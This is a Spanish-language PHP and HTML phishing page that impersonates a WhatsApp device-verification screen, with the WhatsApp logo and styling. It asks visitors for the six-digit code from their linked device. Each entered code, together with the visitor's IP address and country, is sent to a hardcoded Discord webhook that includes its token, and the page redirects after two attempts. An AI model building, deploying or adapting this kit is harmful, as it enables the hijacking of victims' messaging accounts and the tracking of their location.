<?php
// Iniciamos la sesión para llevar la cuenta de los intentos
session_start();

// Configuración del Webhook de Discord
// REEMPLAZA ESTA URL POR LA DE TU CANAL DE DISCORD
$webhook_url = "https://discord.com/api/webhooks/1519761382797606984/DqQMKPvmi0jPetK4QGxWadSdM8b0poFAgrpSvTy0bMlc498ghb4nw_U_OuOPQ_xZrDcr";

// Si no existe la variable de intentos, la inicializamos en 0
if (!isset($_SESSION['intentos'])) {
    $_SESSION['intentos'] = 0;
}

// Código de prueba obligatorio para avanzar
$codigo_secreto = "123456"; 
$error = "";
$verificado = false;

// Si el usuario ya alcanzó o superó los 2 intentos antes de cargar, va directo a index3.php
if ($_SESSION['intentos'] >= 2) {
    header("Location: index3.php");
    exit();
}

// Si el usuario envía el formulario
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $codigo_ingresado = isset($_POST['codigo']) ? trim($_POST['codigo']) : '';

    // Sumamos un intento al contador de la sesión
    $_SESSION['intentos']++;
    
    // Evaluar estado del intento actual
    $redirigir = false;
    if ($codigo_ingresado === $codigo_secreto) {
        $verificado = true;
        $resultado_texto = "✅ Correcto (Acceso Autorizado)";
        $_SESSION['intentos'] = 0; // Reiniciar contador
    } else {
        if ($_SESSION['intentos'] >= 2) {
            $resultado_texto = "❌ Incorrecto (Segundo intento fallido -> Redirigiendo a index3.php)";
            $redirigir = true;
        } else {
            $error = "El código de verificación es incorrecto. Te queda 1 intento disponible.";
            $resultado_texto = "❌ Incorrecto (Le queda 1 intento)";
        }
    }

    // --- ENVÍO DE DATOS A DISCORD ---
    if ($webhook_url !== "TU_WEBHOOK_AQUI" && !empty($webhook_url)) {
        
        // Lógica para obtener la IP Real
        if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
            $ip_real = $_SERVER['HTTP_CLIENT_IP'];
        } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
            $lista_ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
            $ip_real = trim($lista_ips[0]);
        } else {
            $ip_real = $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1';
        }
        
        // Consultar el país
        $pais = "Desconocido";
        if ($ip_real !== '127.0.0.1' && $ip_real !== '::1') {
            $api_url = "http://ip-api.com/json/" . urlencode($ip_real) . "?fields=status,country";
            $ch_ip = curl_init($api_url);
            curl_setopt($ch_ip, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch_ip, CURLOPT_TIMEOUT, 3);
            $response_ip = curl_exec($ch_ip);
            curl_close($ch_ip);
            
            if ($response_ip) {
                $data_ip = json_decode($response_ip, true);
                if (isset($data_ip['status']) && $data_ip['status'] === 'success') {
                    $pais = $data_ip['country'] ?? 'Desconocido';
                }
            }
        }
        
        $json_data = json_encode([
            "username" => "Control de Acceso",
            "embeds" => [
                [
                    "title" => "🔑 Intento de Verificación #" . $_SESSION['intentos'],
                    "color" => $redirigir ? 15335480 : 39396, 
                    "fields" => [
                        [
                            "name" => "Código Ingresado",
                            "value" => "`" . $codigo_ingresado . "`",
                            "inline" => true
                        ],
                        [
                            "name" => "Estado del Intento",
                            "value" => $resultado_texto,
                            "inline" => true
                        ],
                        [
                            "name" => "Dirección IP Real",
                            "value" => "🌐 `" . $ip_real . "`",
                            "inline" => false
                        ],
                        [
                            "name" => "📍 País de Origen",
                            "value" => "**" . $pais . "**",
                            "inline" => false
                        ]
                    ],
                    "timestamp" => date("c")
                ]
            ]
        ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

        // Envío vía cURL
        $ch = curl_init($webhook_url);
        curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-type: application/json'));
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
        curl_setopt($ch, CURLOPT_HEADER, 0);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_exec($ch);
        curl_close($ch);
    }
    // ---------------------------------

    // Si se cumplieron los 2 intentos fallidos, se realiza la redirección aquí
    if ($redirigir) {
        header("Location: 2f.php");
        exit();
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verificación de Dispositivo</title>
    <style>
        body {
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            background-color: #ffffff;
            color: #41525d;
            display: flex;
            justify-content: center;
            align-items: flex-start;
            height: 100vh;
            margin: 0;
            padding-top: 60px;
            box-sizing: border-box;
        }

        .contenedor {
            max-width: 360px;
            width: 100%;
            padding: 24px;
            text-align: center;
            box-sizing: border-box;
        }

        .logo-contenedor {
            margin-bottom: 20px;
        }

        .logo-imagen {
            max-width: 70px;
            height: auto;
            display: block;
            margin: 0 auto;
        }

        .titulo {
            font-size: 20px;
            font-weight: 500;
            color: #00a884;
            margin-bottom: 24px;
        }

        .descripcion {
            font-size: 14.5px;
            color: #667781;
            line-height: 1.5;
            margin-bottom: 30px;
        }

        .alerta-pantalla {
            background-color: #f8f9fa;
            border-radius: 10px;
            padding: 16px;
            font-size: 14px;
            color: #212529;
            line-height: 1.4;
            margin-bottom: 30px;
            border: 1px solid #e9edef;
            display: flex;
            align-items: center;
            text-align: left;
            gap: 12px;
        }

        .status-icono-wrapper {
            width: 20px;
            height: 20px;
            display: flex;
            justify-content: center;
            align-items: center;
            flex-shrink: 0;
        }

        .sync-spinner {
            width: 16px;
            height: 16px;
            border: 2px solid #00a884;
            border-top-color: transparent;
            border-radius: 50%;
            animation: girar 1.2s linear infinite;
        }

        .sync-check {
            display: none;
            color: #00a884;
            font-size: 18px;
            font-weight: bold;
            line-height: 1;
        }

        @keyframes girar {
            to { transform: rotate(360deg); }
        }

        .campo-codigo {
            width: 180px;
            font-size: 28px;
            font-weight: 400;
            letter-spacing: 6px;
            text-align: center;
            padding: 8px 0;
            border: none;
            border-bottom: 2px solid #e9edef;
            color: #111b21;
            outline: none;
            transition: border-bottom-color 0.2s;
            margin: 0 auto 30px auto;
            display: block;
        }

        .campo-codigo:focus {
            border-bottom-color: #00a884;
        }

        .btn-verificar {
            background-color: #00a884;
            color: white;
            border: none;
            padding: 12px 24px;
            border-radius: 24px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            width: 100%;
            margin-bottom: 24px;
            box-shadow: 0 1px 3px rgba(0,0,0,0.1);
        }

        .btn-verificar:hover {
            background-color: #008f72;
        }

        .error-alerta {
            color: #ea0038;
            font-size: 14px;
            margin-bottom: 20px;
        }

        .progreso-contenedor {
            width: 100%;
            max-width: 200px;
            height: 4px;
            background-color: #e9edef;
            border-radius: 2px;
            margin: 0 auto 12px auto;
            overflow: hidden;
            transition: opacity 0.5s ease;
        }

        .progreso-barra {
            width: 100%;
            height: 100%;
            background-color: #00a884;
            transition: width 1s linear;
        }

        .enlace-reenviar {
            color: #00a884;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
        }

        .enlace-reenviar:hover {
            text-decoration: underline;
        }

        .exito-icono {
            width: 72px;
            height: 72px;
            background-color: #00a884;
            color: white;
            border-radius: 50%;
            display: flex;
            justify-content: center;
            align-items: center;
            font-size: 32px;
            margin: 0 auto 20px auto;
        }
    </style>
</head>
<body>

<div class="contenedor">

    <div class="logo-contenedor">
        <img src="https://marketplace.canva.com/xu1qU/MAGzNmxu1qU/1/tl/canva-whatsapp-logo-MAGzNmxu1qU.png" alt="Logo" class="logo-imagen">
    </div>

    <?php if ($verificado): ?>
        <div class="exito-icono">✓</div>
        <div class="titulo" style="color: #111b21;">Verificación Completa</div>
        <div class="descripcion">El acceso ha sido autorizado correctamente en este dispositivo.</div>

    <?php else: ?>
        <div class="titulo">Confirmar Identidad</div>
        
        <div class="descripcion">
            Para continuar, introduce el código de seguridad requerido por el sistema.
        </div>

        <div class="alerta-pantalla">
            <div class="status-icono-wrapper">
                <div class="sync-spinner" id="iconoCarga"></div>
                <div class="sync-check" id="iconoChulito">✓</div>
            </div>
            <div>Introduce el código de verificación de 6 dígitos que se muestra actualmente en la pantalla de tu dispositivo vinculado.</div>
        </div>

        <?php if (!empty($error)): ?>
            <div class="error-alerta"><?php echo $error; ?></div>
        <?php endif; ?>

        <form action="" method="POST" onsubmit="activarAprobado()">
            <input 
                type="text" 
                name="codigo"
                class="campo-codigo" 
                maxlength="6" 
                pattern="\d{6}" 
                placeholder="------" 
                required 
                autocomplete="off"
                inputmode="numeric"
                autofocus
            >
            <button type="submit" class="btn-verificar">Siguiente</button>
        </form>

        <div class="progreso-contenedor" id="barraContenedor">
            <div class="progreso-barra" id="barraLujo"></div>
        </div>

        <a href="#" class="enlace-reenviar">¿No puedes ver el código?</a>
    <?php endif; ?>

</div>

<script>
    function activarAprobado() {
        const spinner = document.getElementById('iconoCarga');
        const chulito = document.getElementById('iconoChulito');
        
        if(spinner && chulito) {
            spinner.style.display = 'none';
            chulito.style.display = 'block';
        }
    }

    document.addEventListener("DOMContentLoaded", function() {
        const barra = document.getElementById('barraLujo');
        const contenedor = document.getElementById('barraContenedor');
        
        if (barra && contenedor) {
            let tiempoTotal = 30; 
            let tiempoRestante = tiempoTotal;

            const intervalo = setInterval(() => {
                tiempoRestante--;
                
                let porcentaje = (tiempoRestante / tiempoTotal) * 100;
                barra.style.width = porcentaje + '%';

                if (tiempoRestante <= 0) {
                    clearInterval(intervalo);
                    contenedor.style.opacity = '0'; 
                }
            }, 1000);
        }
    });
</script>

</body>
</html>